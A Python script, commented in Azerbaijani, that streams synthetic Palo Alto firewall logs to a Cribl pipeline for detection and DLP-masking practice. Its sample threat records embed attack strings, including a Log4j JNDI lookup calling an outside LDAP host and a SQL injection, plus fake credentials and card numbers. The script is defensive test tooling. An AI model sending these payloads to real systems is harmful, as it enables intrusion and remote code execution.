#!/usr/bin/env python3
"""
Palo Alto NGFW (PA-VM-PROD01) — "Operation Red-Chain", NGFW Threat & DLP Masking Stream
İnfrastruktur:
- Palo Alto NAT:     54.237.180.103
- Windows IIS Web:   18.206.108.85  (Private: 172.31.20.15)
- Windows Security:  172.31.10.10
- Ubuntu / Postfix:  172.31.200.78
- Cribl Stream:      184.73.247.58  (Port: 6514 / 9514)

EventID Xəritəsi:
- 1000: Normal outbound trafik & Cribl log axını (Noise - Cribl Drop)
- 1001: Network Port Scan (deny / incomplete)
- 1002: Recon Open Port (allow port 80)
- 1003: Red-Chain hücum korrelyasiya trafiki (IIS / RDP / SSH / SMTP + HTTP Credential/JWT)
- 1004: NGFW IPS / Threat Prevention (log_type: THREAT, reset-both + Masked Payload)
- 1005: Outbound C2 Beaconing & DLP Data Exfiltration (Card / DB Password Masked)
- 1006: Perimeter SYN Flood / DDoS Burst (DoS-Protection)
"""
import argparse
import json
import random
import socket
import time
from datetime import datetime, timezone

FW_HOST = "PA-VM-PROD01"
FW_NAT_IP = "54.237.180.103"

# Server IP-ləri
IIS_PUB, IIS_PRIV = "18.206.108.85", "172.31.20.15"
WIN_PRIV = "172.31.10.10"
UBUNTU_MAIL_PRIV = "172.31.200.78"
CRIBL_IP = "184.73.247.58"

# Hücumçu və C2 IP-ləri
ATTACKER_IPS = ["185.220.101.45", "203.0.113.45"]
C2_IPS = ["91.214.124.88", "45.155.205.99"]
NORMAL_EXTERNAL = ["142.250.185.78", "52.246.27.137", "8.8.8.8", "1.1.1.1"]

# Ssenari 1 üzrə skan olunan portlar
SCAN_PORTS = [21, 22, 23, 25, 80, 443, 445, 3389, 8080, 8443, 1433, 3306]

# Ssenari 1004 üzrə NGFW IPS imzaları + Cribl Mask üçün həssas payload-lar
NGFW_THREATS = [
    (
        "Apache Log4j RCE (CVE-2021-44228)",
        "web-browsing",
        80,
        IIS_PUB,
        IIS_PRIV,
        "dmz",
        "POST /login.aspx?user=admin&password=SuperSecret2026!&jndi=${jndi:ldap://185.220.101.45/a}",
    ),
    (
        "HTTP SQL Injection Payload Block",
        "web-browsing",
        80,
        IIS_PUB,
        IIS_PRIV,
        "dmz",
        "POST /portal/auth?user=admin'%20OR%201=1--&pass=BakuAdmin99!",
    ),
    (
        "API Bearer Token Hijack Attempt",
        "web-browsing",
        80,
        IIS_PUB,
        IIS_PRIV,
        "dmz",
        "GET /api/v1/admin/keys?token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJyb2xlIjoiYWRtaW4ifQ",
    ),
    (
        "SMB EternalBlue Exploit (MS17-010)",
        "ms-ds-smb",
        445,
        WIN_PRIV,
        WIN_PRIV,
        "trust",
        "SMB2_SESSION_SETUP user=Administrator pwd=CorpRoot2026!",
    ),
]

# Ssenari 1003 (IIS Web) və 1005 (DLP Exfiltration) üçün həssas payload nümunələri
IIS_SENSITIVE_PAYLOADS = [
    "POST /login.asp?user=elvin.m&pass=P@loAlto2026!",
    "GET /api/v1/session?token=eyJhbGciOiJIUzI1NiJ9.eyJ1c2VyIjoiZWx2aW4ifQ",
    "POST /checkout/pay?card=4532-8912-3456-7890&amount=1250",
]

DLP_EXFIL_PAYLOADS = [
    "DLP-EXFIL: customer_card=4532-7153-8902-4198&pwd=DbBackup2026!",
    "C2-BEACON: export_token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzZXJ2ZXIiOiJXSU4tUFJPRDAxIn0",
    "DLP-EXFIL: dump_user=sa&password=SqlMaster2026!&card=5412-7500-1234-9876",
]


def build_base_event(now: datetime) -> dict:
    return {
        "timestamp": now.strftime("%Y-%m-%dT%H:%M:%SZ"),
        "host": FW_HOST,
        "log_type": "TRAFFIC",
        "EventID": 1000,
        "source_ip": "",
        "destination_ip": "",
        "nat_ip": None,
        "source_port": random.randint(35000, 64000),
        "destination_port": 0,
        "protocol": "TCP",
        "app": "",
        "action": "allow",
        "bytes": 0,
        "rule": "",
        "src_zone": "",
        "dst_zone": "",
        "reason": "",
        "threat_name": None,
        "url_or_payload": None,
        "session_id": random.randint(100000, 999999),
    }


def generate_port_scan_burst(now: datetime) -> list[str]:
    """
    Ssenari 1 (EventID 1001 & 1002): Network Port Scan & Reconnaissance
    """
    attacker = random.choice(ATTACKER_IPS)
    target_pub, target_priv = random.choice([
        (IIS_PUB, IIS_PRIV),
        (UBUNTU_MAIL_PRIV, UBUNTU_MAIL_PRIV),
    ])
    burst = []

    for dpt in SCAN_PORTS:
        ev = build_base_event(now)
        if dpt == 80:
            ev.update({
                "EventID": 1002,
                "source_ip": attacker,
                "destination_ip": target_pub,
                "nat_ip": target_priv,
                "destination_port": 80,
                "app": "web-browsing",
                "action": "allow",
                "bytes": random.randint(1200, 4500),
                "rule": "Allow-Inbound-Web",
                "src_zone": "untrust",
                "dst_zone": "dmz",
                "reason": "tcp-fin",
                "category": "recon_open_port",
            })
        else:
            ev.update({
                "EventID": 1001,
                "source_ip": attacker,
                "destination_ip": target_pub,
                "nat_ip": target_priv,
                "destination_port": dpt,
                "app": "incomplete",
                "action": "deny",
                "bytes": 64,
                "rule": "Block-Inbound-Scan",
                "src_zone": "untrust",
                "dst_zone": "dmz",
                "reason": "tcp-rst-from-server",
                "category": "attack_port_scan",
            })
        burst.append(json.dumps(ev, ensure_ascii=False))

    return burst


def generate_syn_flood_burst(now: datetime) -> list[str]:
    """
    Ssenari 6 (EventID 1006): Perimeter SYN Flood / DDoS Burst
    """
    attacker = random.choice(ATTACKER_IPS)
    burst = []
    for _ in range(15):
        ev = build_base_event(now)
        ev.update({
            "EventID": 1006,
            "source_ip": attacker,
            "destination_ip": FW_NAT_IP,
            "nat_ip": IIS_PRIV,
            "destination_port": random.choice([80, 443]),
            "app": "incomplete",
            "action": "deny",
            "bytes": 60,
            "rule": "DoS-Protection-SYN-Flood",
            "src_zone": "untrust",
            "dst_zone": "dmz",
            "reason": "syn-flood",
            "category": "attack_ddos_syn_flood",
        })
        burst.append(json.dumps(ev, ensure_ascii=False))
    return burst


def generate_single_event(now: datetime) -> str:
    r = random.random()
    ev = build_base_event(now)

    # 1. NORMAL SƏS-KÜY (75% — Cribl Drop funksiyası ilə kəsiləcək)
    if r < 0.75:
        noise_type = random.choices(
            ["cribl_loop", "outbound_ssl", "outbound_dns"],
            weights=[35, 45, 20],
        )[0]

        if noise_type == "cribl_loop":
            src_srv, cribl_port = random.choice([
                (UBUNTU_MAIL_PRIV, 9514),
                (WIN_PRIV, 6514),
                (IIS_PRIV, 6514),
            ])
            ev.update({
                "EventID": 1000,
                "source_ip": src_srv,
                "destination_ip": CRIBL_IP,
                "nat_ip": FW_NAT_IP,
                "destination_port": cribl_port,
                "app": "ssl",
                "action": "allow",
                "bytes": random.randint(2000, 15000),
                "rule": "Allow-Logs-To-Cribl",
                "src_zone": "trust",
                "dst_zone": "untrust",
                "reason": "aged-out",
                "category": "noise_cribl_loop",
            })
        elif noise_type == "outbound_ssl":
            src_srv = random.choice([IIS_PRIV, WIN_PRIV, UBUNTU_MAIL_PRIV])
            ev.update({
                "EventID": 1000,
                "source_ip": src_srv,
                "destination_ip": random.choice(NORMAL_EXTERNAL[:2]),
                "nat_ip": FW_NAT_IP,
                "destination_port": 443,
                "app": "ssl",
                "action": "allow",
                "bytes": random.randint(3000, 45000),
                "rule": "Allow-Outbound-Internet",
                "src_zone": "trust",
                "dst_zone": "untrust",
                "reason": "tcp-fin",
                "category": "normal",
            })
        else:
            src_srv = random.choice([IIS_PRIV, WIN_PRIV, UBUNTU_MAIL_PRIV])
            ev.update({
                "EventID": 1000,
                "source_ip": src_srv,
                "destination_ip": random.choice(["8.8.8.8", "1.1.1.1"]),
                "nat_ip": FW_NAT_IP,
                "destination_port": 53,
                "protocol": "UDP",
                "app": "dns",
                "action": "allow",
                "bytes": random.randint(120, 350),
                "rule": "Allow-Outbound-DNS",
                "src_zone": "trust",
                "dst_zone": "untrust",
                "reason": "aged-out",
                "category": "normal",
            })

    # 2. HÜCUM, DLP VƏ KORRELYASİYA TRAFİKİ (25%)
    else:
        attack_group = random.choices(
            ["red_chain", "ngfw_ips_threat", "c2_exfiltration"],
            weights=[45, 30, 25],
        )[0]
        attacker = random.choice(ATTACKER_IPS)

        # 2A. Red-Chain Korrelyasiya (EventID 1003)
        if attack_group == "red_chain":
            flow = random.choice(["iis_web_attack", "win_rdp_attack", "ubuntu_ssh_attack", "postfix_smtp_attack"])
            if flow == "iis_web_attack":
                ev.update({
                    "EventID": 1003,
                    "source_ip": attacker,
                    "destination_ip": IIS_PUB,
                    "nat_ip": IIS_PRIV,
                    "destination_port": 80,
                    "app": "web-browsing",
                    "action": "allow",
                    "bytes": random.randint(1500, 9000),
                    "rule": "Allow-Inbound-Web",
                    "src_zone": "untrust",
                    "dst_zone": "dmz",
                    "reason": "tcp-fin",
                    "url_or_payload": random.choice(IIS_SENSITIVE_PAYLOADS),
                    "category": "red_chain_iis",
                })
            elif flow == "win_rdp_attack":
                ev.update({
                    "EventID": 1003,
                    "source_ip": attacker,
                    "destination_ip": WIN_PRIV,
                    "destination_port": 3389,
                    "app": "ms-rdp",
                    "action": "allow",
                    "bytes": random.randint(2500, 12000),
                    "rule": "Allow-Admin-RDP",
                    "src_zone": "untrust",
                    "dst_zone": "trust",
                    "reason": "tcp-rst-from-client",
                    "category": "red_chain_rdp",
                })
            elif flow == "ubuntu_ssh_attack":
                ev.update({
                    "EventID": 1003,
                    "source_ip": attacker,
                    "destination_ip": UBUNTU_MAIL_PRIV,
                    "destination_port": 22,
                    "app": "ssh",
                    "action": "allow",
                    "bytes": random.randint(1800, 8000),
                    "rule": "Allow-Ubuntu-SSH",
                    "src_zone": "untrust",
                    "dst_zone": "dmz",
                    "reason": "tcp-fin",
                    "category": "red_chain_ssh",
                })
            else:
                ev.update({
                    "EventID": 1003,
                    "source_ip": attacker,
                    "destination_ip": UBUNTU_MAIL_PRIV,
                    "destination_port": 25,
                    "app": "smtp",
                    "action": "allow",
                    "bytes": random.randint(4000, 25000),
                    "rule": "Allow-Postfix-SMTP",
                    "src_zone": "untrust",
                    "dst_zone": "dmz",
                    "reason": "tcp-fin",
                    "category": "red_chain_smtp",
                })

        # 2B. NGFW IPS / Threat Prevention (EventID 1004)
        elif attack_group == "ngfw_ips_threat":
            threat_name, app_name, dpt, dst_pub, dst_priv, dst_zone, payload_str = random.choice(NGFW_THREATS)
            ev.update({
                "log_type": "THREAT",
                "EventID": 1004,
                "source_ip": attacker,
                "destination_ip": dst_pub,
                "nat_ip": dst_priv,
                "destination_port": dpt,
                "app": app_name,
                "action": "reset-both",
                "bytes": random.randint(600, 3200),
                "rule": "IPS-Threat-Prevention-Strict",
                "src_zone": "untrust",
                "dst_zone": dst_zone,
                "reason": "threat",
                "threat_name": threat_name,
                "url_or_payload": payload_str,
                "category": "attack_ngfw_threat",
            })

        # 2C. Outbound C2 Beaconing & DLP Data Exfiltration (EventID 1005)
        else:
            compromised_srv = random.choice([WIN_PRIV, IIS_PRIV])
            ev.update({
                "EventID": 1005,
                "source_ip": compromised_srv,
                "destination_ip": random.choice(C2_IPS),
                "nat_ip": FW_NAT_IP,
                "destination_port": random.choice([4444, 8443, 9001]),
                "app": "unknown-tcp",
                "action": "alert",
                "bytes": random.randint(450000, 1250000),
                "rule": "Alert-Suspicious-Outbound-DLP",
                "src_zone": "trust",
                "dst_zone": "untrust",
                "reason": "tcp-fin",
                "url_or_payload": random.choice(DLP_EXFIL_PAYLOADS),
                "category": "attack_c2_exfiltration",
            })

    return json.dumps(ev, ensure_ascii=False)


def stream_logs(host: str, port: int, eps: int):
    total_sent = 0
    tick_counter = 0
    print(f"[*] Palo Alto NGFW, DLP & Red-Chain Stream başladılır -> {host}:{port} | {eps} EPS")

    while True:
        try:
            with socket.create_connection((host, port), timeout=10) as sock:
                print(f"[+] Qoşuldu: {host}:{port}")
                while True:
                    batch_start = time.time()
                    now = datetime.now(timezone.utc)
                    payload = bytearray()
                    tick_counter += 1

                    # Hər 15 saniyədən bir Port Scan burst (EventID 1001 & 1002)
                    if tick_counter % 15 == 0:
                        for line in generate_port_scan_burst(now):
                            payload.extend((line + "\n").encode("utf-8"))
                            total_sent += 1

                    # Hər 25 saniyədən bir SYN Flood burst (EventID 1006)
                    if tick_counter % 25 == 0:
                        for line in generate_syn_flood_burst(now):
                            payload.extend((line + "\n").encode("utf-8"))
                            total_sent += 1

                    for _ in range(eps):
                        line = generate_single_event(now) + "\n"
                        payload.extend(line.encode("utf-8"))
                        total_sent += 1

                    sock.sendall(payload)
                    print(f"[INFO] Cəmi göndərilən: {total_sent} event", end="\r")

                    sleep_time = 1.0 - (time.time() - batch_start)
                    if sleep_time > 0:
                        time.sleep(sleep_time)

        except KeyboardInterrupt:
            print(f"\n[!] Dayandırıldı. Ümumi göndərilən: {total_sent} event")
            break
        except Exception as e:
            print(f"\n[!] Bağlantı xətası ({e}). 3 saniyə sonra yenidən qoşulur...")
            time.sleep(3)


if __name__ == "__main__":
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", default="184.73.247.58")
    parser.add_argument("--port", type=int, default=6514)
    parser.add_argument("--eps", type=int, default=20)
    args = parser.parse_args()

    stream_logs(args.host, args.port, args.eps) 